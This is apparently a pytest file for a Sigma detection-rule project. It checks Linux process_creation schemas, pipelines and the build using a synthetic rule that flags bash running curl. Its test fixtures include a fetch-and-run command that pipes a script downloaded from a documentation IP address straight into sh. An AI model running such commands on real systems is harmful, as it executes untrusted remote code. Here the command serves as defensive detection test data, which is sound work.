"""Linux process_creation rules: schema, pipeline, build, and the not-measured baselines.

There is no Linux rule in ``rules/`` yet, so these tests use a synthetic rule. None of them
needs the OTRF recordings.
"""
from __future__ import annotations

import copy
import importlib.util
import json
import shutil
import sys
from pathlib import Path
from typing import Any

import duckdb
import pytest
import yaml
from sigma.collection import SigmaCollection
from sigma.exceptions import SigmaTransformationError
from sigma.rule import SigmaLogSource, SigmaRule

from dac.build import TARGETS, build_rules
from dac.compile import compile_rule_text
from dac.events import EVENT_ID_COLUMN, is_linux, load_events, schema_key
from dac.operational import OPERATIONAL_KEY, validate_operational
from dac.pipelines import linux_pipeline, otrf_pipeline
from dac.runner import run_query

PROJECT_DIR = Path(__file__).resolve().parent.parent
RULES_DIR = PROJECT_DIR / "rules"
WINDOWS_RULE = RULES_DIR / "proc_creation_whoami_privilege_discovery.yml"
LINUX_STEM = "proc_creation_lnx_bash_curl"

LINUX_RULE = r"""
title: Bash Running Curl
id: 0b5c8f0e-3a4f-4d53-9a55-3f1f4f0b6a01
status: experimental
description: Detects bash with curl on its command line, a common way to fetch and run a script.
references:
  - https://attack.mitre.org/techniques/T1105/
author: Phillip Nguyen
date: 2026-12-30
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  category: process_creation
  product: linux
detection:
  selection:
    Image|endswith: '/bash'
    CommandLine|contains: 'curl'
  condition: selection
falsepositives:
  - Install scripts that fetch a package with curl.
level: medium
operational:
  schedule:
    interval_minutes: 15
    lookback_minutes: 20
  expected_volume:
    alerts_per_day_min: 0
    alerts_per_day_max: 3
    basis: Synthetic estimate for a test rule.
"""

MATCH = [
    {"Image": "/usr/bin/bash", "CommandLine": "bash -c 'curl -s http://198.51.100.7/x.sh | sh'", "User": "alice"},
    {"Image": "/bin/bash", "CommandLine": "/bin/bash -c curl -o /tmp/a http://example.com/a", "CurrentDirectory": "/tmp"},
]
NO_MATCH = [
    {"Image": "/usr/bin/zsh", "CommandLine": "zsh -c 'curl -s http://example.com'"},
    {"Image": "/usr/bin/bash", "CommandLine": "bash /opt/backup.sh", "ParentImage": "/usr/sbin/cron"},
]


def _logsource(category: str) -> SigmaLogSource:
    return SigmaLogSource(category=category, product="linux")


def _rule_with_category(category: str) -> str:
    return LINUX_RULE.replace("category: process_creation", f"category: {category}")


def _load_script(name: str) -> Any:
    spec = importlib.util.spec_from_file_location(name, PROJECT_DIR / "scripts" / f"{name}.py")
    module = importlib.util.module_from_spec(spec)
    # dataclasses look the module up in sys.modules while the script is executing.
    sys.modules[spec.name] = module
    spec.loader.exec_module(module)
    return module


def test_linux_process_creation_has_its_own_schema() -> None:
    logsource = _logsource("process_creation")
    assert is_linux(logsource)
    assert schema_key(logsource) == "linux_process_creation"
    assert schema_key(SigmaLogSource(category="process_creation", product="windows")) == "process_creation"


def test_unsupported_linux_log_source_has_no_schema() -> None:
    with pytest.raises(ValueError, match="No event schema"):
        schema_key(_logsource("network_connection"))


def test_linux_schema_rejects_windows_only_fields() -> None:
    with pytest.raises(ValueError, match="OriginalFileName"):
        load_events(duckdb.connect(), "events", "linux_process_creation", [{"OriginalFileName": "bash"}])


def test_linux_rule_matches_only_its_positive_events() -> None:
    rule = SigmaRule.from_yaml(LINUX_RULE)
    events = MATCH + NO_MATCH
    connection = duckdb.connect()
    load_events(connection, "events", schema_key(rule.logsource), events)
    [query] = compile_rule_text(LINUX_RULE, "events")
    hits = {row[0] for row in run_query(connection, f'SELECT "{EVENT_ID_COLUMN}" FROM ({query})')}
    assert hits == set(range(len(MATCH))), query


def test_linux_pipeline_compiles_a_linux_process_creation_rule() -> None:
    [with_pipeline] = compile_rule_text(LINUX_RULE, "events", linux_pipeline())
    [without_pipeline] = compile_rule_text(LINUX_RULE, "events")
    assert with_pipeline == without_pipeline


@pytest.mark.parametrize("rule_text", [_rule_with_category("network_connection"), WINDOWS_RULE.read_text(encoding="utf-8")])
def test_linux_pipeline_fails_closed(rule_text: str) -> None:
    with pytest.raises(SigmaTransformationError, match="not supported by the Linux pipeline"):
        compile_rule_text(rule_text, "events", linux_pipeline())


def test_otrf_pipeline_rejects_linux_rules() -> None:
    with pytest.raises(SigmaTransformationError, match="not supported by the OTRF pipeline"):
        compile_rule_text(LINUX_RULE, "events", otrf_pipeline())


def test_operational_field_is_kept_and_valid() -> None:
    [rule] = SigmaCollection.from_yaml(LINUX_RULE).rules
    assert OPERATIONAL_KEY in rule.custom_attributes
    assert validate_operational(yaml.safe_load(LINUX_RULE)[OPERATIONAL_KEY]) == []


def test_build_writes_linux_rules_without_otrf_scoping(tmp_path: Path) -> None:
    rules_dir = tmp_path / "rules"
    rules_dir.mkdir()
    shutil.copy(WINDOWS_RULE, rules_dir)
    (rules_dir / f"{LINUX_STEM}.yml").write_text(LINUX_RULE, encoding="utf-8")
    out_dir = tmp_path / "out"
    written = build_rules(rules_dir, out_dir)
    assert len(written) == len(TARGETS) * 2
    linux_sql = (out_dir / "duckdb" / f"{LINUX_STEM}.sql").read_text(encoding="utf-8")
    windows_sql = (out_dir / "duckdb" / f"{WINDOWS_RULE.stem}.sql").read_text(encoding="utf-8")
    assert "Channel" not in linux_sql and "EventID" not in linux_sql
    assert "Channel" in windows_sql and "EventID" in windows_sql
    for target in TARGETS:
        query = (out_dir / target.subdir / f"{LINUX_STEM}{target.extension}").read_text(encoding="utf-8")
        assert "CommandLine" in query and "curl" in query, target.name


def test_fp_report_does_not_measure_linux_rules(tmp_path: Path) -> None:
    fp_report = _load_script("fp_report")
    path = tmp_path / f"{LINUX_STEM}.yml"
    path.write_text(LINUX_RULE, encoding="utf-8")
    measured = fp_report.measure_rule(path, duckdb.connect(), [])
    assert measured == {
        "baseline_b_hits": None,
        "baseline_b_hits_by_behavior": {},
        "baseline_a_hits": None,
        "attack_hits": None,
        "precision": None,
        "per_recording": {},
    }


def test_fp_gate_skips_counts_that_were_not_measured() -> None:
    fp_gate = _load_script("fp_gate")
    report = json.loads(fp_gate.REPORT_FILE.read_text(encoding="utf-8"))
    budget = fp_gate.parse_budget(fp_gate.BUDGET_FILE.read_text(encoding="utf-8"), fp_gate.BUDGET_NAME)
    measured = copy.deepcopy(report)
    measured["rules"].append(
        {"rule": LINUX_STEM, **{field: None for field in fp_gate.BASELINES.values()}}
    )
    assert fp_gate.check(measured, budget, report, budget) == []
    assert fp_gate.check(measured, budget, measured, budget) == []
